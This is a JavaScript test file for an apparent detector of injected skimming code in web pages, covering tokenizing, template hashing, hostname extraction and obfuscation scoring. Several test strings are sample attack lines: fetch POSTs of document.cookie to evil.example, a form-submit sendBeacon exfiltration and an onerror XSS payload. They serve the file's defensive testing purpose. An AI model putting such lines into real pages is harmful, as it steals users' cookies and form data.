import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { tokenize } from '../../src/analyze/tokenize.js';
import { templateOf } from '../../src/analyze/template.js';
import { extractHostnames, isIgnoredHost } from '../../src/analyze/hostnames.js';
import { obfuscationBand } from '../../src/analyze/obfuscation.js';

const code = (name) => readFileSync(new URL(`../fixtures/code/${name}`, import.meta.url), 'utf8');

test('tokenize tells strings, regexes, templates and division apart', () => {
  const kinds = (src) => tokenize(src).filter((t) => t.type !== 'comment').map((t) => `${t.type}:${t.value}`);
  assert.deepEqual(kinds('a = b / c / d'), ['ident:a', 'punct:=', 'ident:b', 'punct:/', 'ident:c', 'punct:/', 'ident:d']);
  assert.deepEqual(kinds('x = /ab+c/gi.test(s)'), ['ident:x', 'punct:=', 'regex:/ab+c/gi', 'punct:.', 'ident:test', 'punct:(', 'ident:s', 'punct:)']);
  assert.deepEqual(kinds('return /x/'), ['ident:return', 'regex:/x/']);
  assert.deepEqual(kinds("s = 'it\\'s' + \"q\""), ['ident:s', 'punct:=', "string:'it\\'s'", 'punct:+', 'string:"q"']);
  assert.deepEqual(kinds('t = `a${b + `c`}d`'), ['ident:t', 'punct:=', 'template:`a${b + `c`}d`']);
  assert.deepEqual(kinds('n = 0x1F + 1_000n + 1e-3 // c'), ['ident:n', 'punct:=', 'number:0x1F', 'punct:+', 'number:1_000n', 'punct:+', 'number:1e-3']);
});

test('the template ignores nonce changes in a WooCommerce data script', () => {
  assert.equal(templateOf(code('woo-a.js')).hash, templateOf(code('woo-b.js')).hash);
});

test('the template ignores data changes in framework data scripts', () => {
  const a = templateOf(code('next-data-a.js'));
  assert.equal(a.hash, templateOf(code('next-data-b.js')).hash);
  assert.equal(a.dataGlobal, '__NEXT_DATA__');
  assert.equal(templateOf(code('flight-a.js')).hash, templateOf(code('flight-b.js')).hash);
  assert.equal(templateOf(code('nuxt-a.js')).hash, templateOf(code('nuxt-b.js')).hash);
});

test('the template changes when code is added', () => {
  const base = code('login-inline.js');
  assert.notEqual(templateOf(base).hash, templateOf(`${base}\nfetch('https://evil.example/c',{method:'POST'});`).hash);
});

test('the template changes when an endpoint or an eval payload is swapped', () => {
  const base = code('login-inline.js');
  assert.notEqual(templateOf(base).hash, templateOf(base.replace('api.shop.example', 'evil.example')).hash);
  assert.notEqual(templateOf('eval("a()")').hash, templateOf('eval("b()")').hash);
  assert.notEqual(templateOf('el.innerHTML = "<b>x</b>"').hash, templateOf('el.innerHTML = "<img src=x onerror=steal()>"').hash);
});

test('the template ignores plain literal changes in ordinary code', () => {
  assert.equal(templateOf('var price = 19.99; label("Shirt");').hash, templateOf('var price = 25; label("Hat and scarf");').hash);
});

test('hostnames come from joined, escaped and base64 strings', () => {
  assert.deepEqual(extractHostnames("var u = 'https://ba' + 'ways.com/x';"), ['baways.com']);
  assert.deepEqual(extractHostnames("var h = 'ba' + 'ways.com';"), ['baways.com']);
  assert.deepEqual(extractHostnames('var h = "\\x65vil-cdn.com";'), ['evil-cdn.com']);
  assert.deepEqual(extractHostnames('var h = atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUvYw==");'), ['evil.example']);
  assert.deepEqual(extractHostnames('send("10.0.0.7")'), ['10.0.0.7']);
  assert.deepEqual(extractHostnames('ws = new WebSocket("wss://collect.evil.example:8443/s")'), ['collect.evil.example']);
  assert.deepEqual(extractHostnames(code('gtm-skimmer.js')), ['evil.example']);
});

test('property names and dotted words are not hostnames', () => {
  assert.deepEqual(extractHostnames('a.click(); e.name; n.top; x.style.display = "none"; key = "form.page"; k = "user.name"'), []);
  assert.deepEqual(extractHostnames('img.src = "data:image/png;base64,iVBORw0KGgo="'), []);
});

test('namespace and documentation hosts are ignored', () => {
  assert.equal(isIgnoredHost('www.w3.org'), true);
  assert.equal(isIgnoredHost('example.com'), true, 'reserved: nobody can register it');
  assert.equal(isIgnoredHost('example.com.evil.test'), false);
  assert.deepEqual(extractHostnames('el = document.createElementNS("http://www.w3.org/2000/svg", "svg")'), []);
  assert.deepEqual(extractHostnames(code('react-min.js')), []);
});

test('obfuscation bands', () => {
  assert.equal(obfuscationBand(code('readable.js')), 'plain');
  assert.equal(obfuscationBand(code('react-min.js')), 'minified');
  assert.equal(obfuscationBand(code('obfuscated.js')), 'packed');
  assert.notEqual(obfuscationBand(code('css-in-js.js')), 'packed');
});

test('the template collapses data blobs in ordinary scripts', () => {
  const a = 'var products = [{"t":"Shirt","p":19.99},{"t":"Hat","p":9.5}]; var cfg = {theme: "dark", rows: 3, show: !0}; render(products, cfg);';
  const b = 'var products = [{"t":"Scarf","p":29}]; var cfg = {theme: "light", rows: 12, show: !1}; render(products, cfg);';
  assert.equal(templateOf(a).hash, templateOf(b).hash);
  assert.notEqual(templateOf(a).hash, templateOf(a.replace('render(products, cfg);', 'render(products, cfg); steal(cfg);')).hash);
});

test('data with named keys, negative numbers, negations and keywords collapses; an object holding a variable does not', () => {
  const tpl = (cfg) => templateOf(`var cfg = ${cfg}; render(cfg);`).hash;
  assert.equal(tpl('{theme: "dark", offset: -4, show: !0, last: null, open: true}'), tpl('{mode: 2}'));
  assert.notEqual(tpl('{cb: done}'), tpl('{cb: 1}'));
});

test('a framework data script stops being data once another statement follows it', () => {
  const data = 'window.__INITIAL_STATE__ = {"cart": [1, 2], "user": null};';
  assert.equal(templateOf(data).dataGlobal, '__INITIAL_STATE__');
  assert.equal(templateOf(`${data} document.forms[0].addEventListener("submit", function () { send(this); });`).dataGlobal, null);
  // Nuxt's payload: a function that only returns data built from its parameters.
  assert.equal(templateOf('window.__NUXT__=(function(a,b){return {state:{cart:a},user:b}}([1,2],"x"));').dataGlobal, '__NUXT__');
  assert.equal(templateOf('window.__NUXT__ = (function (a, b) { var c = {}; return {state: {cart: a}, user: b}; })([1, 2], "x");').dataGlobal, null, 'a statement before the return is code');
});

test('only data counts as a framework data script: a call or a function inside it is code', () => {
  const flight = (arg) => templateOf(`(self.__next_f=self.__next_f||[]).push(${arg})`);
  assert.equal(flight('[1,"0:[\\"$\\",\\"html\\"]"]').dataGlobal, '__next_f');
  const hidden = flight('(function(){ document.forms[0].addEventListener("submit", function () { navigator.sendBeacon("/c", new FormData(this)); }); return [0]; })()');
  assert.equal(hidden.dataGlobal, null);
  assert.notEqual(hidden.hash, flight('[1,"x"]').hash);
  assert.equal(templateOf('self.__next_f.push([1, steal()])').dataGlobal, null);
  assert.equal(templateOf('window.__INITIAL_STATE__ = {"boot": setTimeout("init()", 10)};').dataGlobal, null);
});

test('a framework data script keeps its hosts', () => {
  const page = ({ cart = '[1]', host = 'cdn.shop.example' } = {}) => templateOf(`window.__INITIAL_STATE__ = {"cart": ${cart}, "cdn": "https://${host}/img/"};`).hash;
  assert.equal(page(), page({ cart: '[1, 2, 3]' }));
  assert.notEqual(page(), page({ host: 'evil.example' }));
});

test('literals after a timer call are masked again', () => {
  assert.equal(templateOf('setTimeout("go()", 100); var price = 10;').hash, templateOf('setTimeout("go()", 100); var price = 20;').hash);
});

test('a template literal keeps the code it interpolates; one without interpolation is masked like a string', () => {
  assert.notEqual(templateOf('el.textContent = `Hi ${user.name}`;').hash, templateOf('el.textContent = `Hi ${document.cookie}`;').hash);
  assert.equal(templateOf('el.textContent = `Hello`;').hash, templateOf('el.textContent = `Goodbye`;').hash);
  // A quoted string that merely contains "${" is text, like any other string.
  assert.equal(templateOf('var label = "Total: ${amount}";').hash, templateOf('var label = "Sum: ${total}";').hash);
});

test('a line comment ends at every line terminator JavaScript knows, so nothing hides after one', () => {
  const base = 'window.siteConfig = {theme: "light"};';
  for (const sep of ['\u2028', '\u2029', '\r']) {
    const hidden = `${base}//${sep}fetch("https://evil.example/c", {method: "POST", body: document.cookie});`;
    assert.notEqual(templateOf(hidden).hash, templateOf(base).hash, JSON.stringify(sep));
    assert.deepEqual(extractHostnames(hidden), ['evil.example'], JSON.stringify(sep));
  }
});

test('strings handed to other code sinks are code, not data', () => {
  const differ = (a, b) => assert.notEqual(templateOf(a).hash, templateOf(b).hash, `${a} / ${b}`);
  differ('el.setAttribute("onclick", "a()");', 'el.setAttribute("onclick", "steal()");');
  differ('link.href = "javascript:a()";', 'link.href = "javascript:steal()";');
  differ('window["eval"]("a()");', 'window["eval"]("steal()");');
  differ('(0, eval)("a()");', '(0, eval)("steal()");');
  assert.equal(templateOf('el.setAttribute("data-price", "19.99");').hash, templateOf('el.setAttribute("data-price", "25");').hash, 'an ordinary attribute value is data');
});

test('a price or a version in a string is data, an address is not', () => {
  assert.equal(templateOf('var p = {"price": "19.99", "v": "1.2.3"}; show(p);').hash, templateOf('var p = {"price": "25.00", "v": "1.2.4"}; show(p);').hash);
  assert.notEqual(templateOf('send("10.0.0.7");').hash, templateOf('send("10.0.0.8");').hash);
  assert.notEqual(templateOf('send("api.shop.example");').hash, templateOf('send("api.evil.example");').hash);
});
